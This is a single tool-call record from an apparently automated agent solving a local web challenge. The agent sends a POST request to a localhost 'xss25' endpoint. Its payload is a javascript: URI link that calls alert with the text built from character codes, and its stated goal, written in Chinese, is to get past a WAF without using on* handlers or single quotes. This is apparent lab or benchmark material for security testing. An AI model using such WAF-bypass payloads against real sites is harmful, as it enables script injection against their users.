# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试不含on前缀和单引号的XSS向量绕过WAF

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test javascript: URI and formaction vectors without on* prefix or single quotes","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"javascript","method":"POST","post-params":"solution=\u003ca href=javascript:alert(String.fromCharCode(88,83,83))\u003eclick\u003c/a\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"human_readable_thought":"测试不含on前缀和单引号的XSS向量绕过WAF","identifier":"xss_waf_bypass_no_on_prefix"}
```

